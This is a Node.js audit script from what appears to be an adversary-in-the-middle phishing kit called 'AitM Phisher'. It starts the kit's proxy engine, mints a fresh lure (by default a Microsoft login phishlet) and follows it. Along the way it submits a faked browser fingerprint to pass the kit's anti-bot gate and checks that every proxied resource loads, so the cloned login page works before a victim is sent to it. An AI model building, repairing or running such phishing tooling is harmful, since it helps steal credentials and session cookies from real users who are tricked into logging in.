// Audit a LIVE app page for missing ports. Because lures live in the running
// app's memory, this spins its own Engine against the SAME base domain from
// setup.json, mints a fresh lure, and follows it — the page the user sees is
// byte-identical (same phishlets, same domain, same port), so the audit is
// representative.
const https = require('https');
const fs = require('fs');
const path = require('path');
const { URL } = require('url');
const { Engine } = require('../src/main/engine.js');

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
const setup = JSON.parse(fs.readFileSync(path.join(process.env.APPDATA, 'AitM Phisher', 'data', 'setup.json'), 'utf8'));
const BASE = setup.baseDomain, PORT = setup.httpsPort;
const CA = fs.readFileSync(path.join(process.env.APPDATA, 'AitM Phisher', 'certs', 'ca.pem'));

const hostsFile = fs.readFileSync('C:/Windows/System32/drivers/etc/hosts', 'utf8');
const localNames = new Set(hostsFile.split('\n')
  .filter((l) => /^\s*127\.0\.0\.1\s/.test(l))
  .map((l) => l.trim().split(/\s+/)[1]).filter(Boolean));

const jar = new Map();
const ck = () => [...jar.entries()].map(([k, v]) => `${k}=${v}`).join('; ');
function req(port, host, p, method = 'GET', extra = {}, body) {
  return new Promise((resolve) => {
    const r = https.request({ host: '127.0.0.1', port, servername: host, method, path: p,
      headers: { host: `${host}:${port}`, 'user-agent': UA, accept: 'text/html,*/*',
                 ...(jar.size ? { cookie: ck() } : {}), ...extra }, ca: CA, timeout: 40000 }, (res) => {
      for (const c of [].concat(res.headers['set-cookie'] || [])) {
        const [pr] = c.split(';'); const i = pr.indexOf('=');
        if (i > 0) jar.set(pr.slice(0, i).trim(), pr.slice(i + 1).trim());
      }
      const ch = []; res.on('data', (c) => ch.push(c));
      res.on('end', () => resolve({ status: res.statusCode, location: res.headers.location || null,
                                    body: Buffer.concat(ch).toString('utf8') }));
    });
    r.on('error', (e) => resolve({ status: 0, error: e.message }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -1, error: 'timeout' }); });
    if (body) r.write(body); r.end();
  });
}

(async () => {
  const PROBE_PORT = 19990; // this script's own instance
  // Use the APP'S cert dir, not the repo's: the leaf must validate against the
  // CA the operator's browser (and this audit) trusts. Mixing the two produces
  // "certificate signature failure" that looks like a proxy fault.
  const appCertDir = path.join(process.env.APPDATA, 'AitM Phisher', 'certs');
  const engine = new Engine({
    root: path.resolve(__dirname, '..'),
    dataDir: path.join(__dirname, 'audit-data'),
    certDir: appCertDir,
    phishletDir: path.join(__dirname, '..', 'phishlets'),
    baseDomain: BASE, httpsPort: PROBE_PORT, httpPort: 19991,
    openExternal: async () => {}
  });
  await engine.start();
  const lure = engine.createLure({ phishlet: process.argv[2] || 'microsoft', path: '/' });
  console.log(`auditing a fresh ${process.argv[2] || 'microsoft'} lure on domain ${BASE}:\n  ${lure.url}`);

  const u = new URL(lure.url);
  let host = u.hostname, p = u.pathname + u.search, final = null;

  for (let i = 0; i < 12; i++) {
    const res = await req(PROBE_PORT, host, p, 'GET', { referer: `https://${host}:${PROBE_PORT}/` });
    if (res.error) console.log(`  hop ${i}: REQUEST ERROR ${res.error}`);
    else console.log(`  hop ${i}: ${host}${p} -> ${res.status}${res.location ? ' -> ' + res.location : ''}`);
    if (/Checking your browser/.test(res.body)) {
      const n = /nonce:\s*"([^"]+)"/.exec(res.body);
      if (n) {
        const fp = await req(PROBE_PORT, host, '/.aitm/fp', 'POST', { 'content-type': 'application/json' }, JSON.stringify({
          nonce: n[1], returnTo: p, canvas: 'abcdefghijklmnopqrst', webglVendor: 'Google Inc. (NVIDIA)',
          webglRenderer: 'ANGLE (NVIDIA)', pluginCount: 5, timezoneOffset: 300, webdriver: false,
          languages: ['en-US'], hardwareConcurrency: 16, deviceMemory: 8, ua: UA }));
        console.log(`  /.aitm/fp -> ${fp.status}`);
        continue;
      }
    }
    if (res.status === 302 && res.location) {
      console.log('  Location header:', res.location);
      const fixed = /^https?:\/\//.test(res.location)
        ? (uu => ({ h: uu.hostname, p: uu.pathname + uu.search }))(new URL(res.location))
        : { h: host, p: res.location };
      host = fixed.h; p = fixed.p; continue;
    }
    if (res.body && res.body.length) { final = { res, host, p }; break; }
    if (!res.location) break;
  }
  if (!final) { console.error('no final page'); await engine.stop(); process.exit(1); }

  const html = final.res.body;
  console.log(`page ${final.res.status}  ${(html.length / 1024).toFixed(0)}KB\n`);

  const refs = new Set();
  for (const m of html.matchAll(/(?:src|href|action)\s*=\s*"((?:https?:)?\/\/[^"]+)"/g)) {
    try { refs.add(new URL(m[1], `https://${host}`).href); } catch (e) {}
  }
  for (const m of html.matchAll(/https:\/\/([a-z0-9.-]+\.[a-z]{2,})(?::(\d+))?\/[^"]*/gi)) {
    refs.add(`https://${m[1]}${m[2] ? ':' + m[2] : ''}/`);
  }

  const hostsFile = fs.readFileSync('C:/Windows/System32/drivers/etc/hosts', 'utf8');
  const localNames = new Set(hostsFile.split('\n')
    .filter((l) => /^\s*127\.0\.0\.1\s/.test(l)).map((l) => l.trim().split(/\s+/)[1]).filter(Boolean));

  let broken = 0, missingPort = 0, failing = 0;
  console.log('referenced hosts / URLs (ours are FETCHED):');
  for (const href of [...refs].sort()) {
    try {
      const uu = new URL(href);
      const ours = uu.hostname === BASE || uu.hostname.endsWith('.' + BASE);
      let status;
      if (ours) {
        const hostOk = localNames.has(uu.hostname);
        const portOk = uu.port === String(PROBE_PORT) || (uu.port === '' && PROBE_PORT === 443);
        if (!hostOk) { status = 'NO-HOSTS-ENTRY'; broken++; }
        else if (!portOk) { status = 'MISSING-PORT'; missingPort++; }
        else {
          // Actually fetch it: a 302 here is the signature of a gate looping
          // (challenge cookie not presented) and it never showed up in a
          // reachability-only check.
          const probe = await req(PROBE_PORT, uu.hostname, uu.pathname + uu.search);
          if (probe.status === 200) status = 'OK 200';
          // A CDN's bare root legitimately 404s (aadcdn.msauth.net/ always has).
          else if (probe.status === 404 && uu.pathname === '/') status = 'OK 404(root)';
          else { status = `FAIL ${probe.status}`; failing++; }
        }
      } else {
        try { await require('dns').promises.resolve4(uu.hostname); status = 'public'; }
        catch (e) { status = 'UNRESOLVABLE'; broken++; }
      }
      console.log(`  ${status.padEnd(16)} ${href.slice(0, 100)}`);
    } catch (e) {}
  }
  console.log(`\n${refs.size} referenced URLs, ${broken} unreachable, ${missingPort} missing port, ${failing} not-200`);
  if (broken === 0 && missingPort === 0 && failing === 0) {
    const port = PORT === 443 ? '' : `:${PORT}`;
    console.log(`\nOPEN THIS IN YOUR BROWSER:\n  https://login.${BASE}${port}/?l=<fresh token from the Lures tab>`);
  }
  await engine.stop();
  process.exit(broken === 0 && missingPort === 0 && failing === 0 ? 0 : 1);
})();
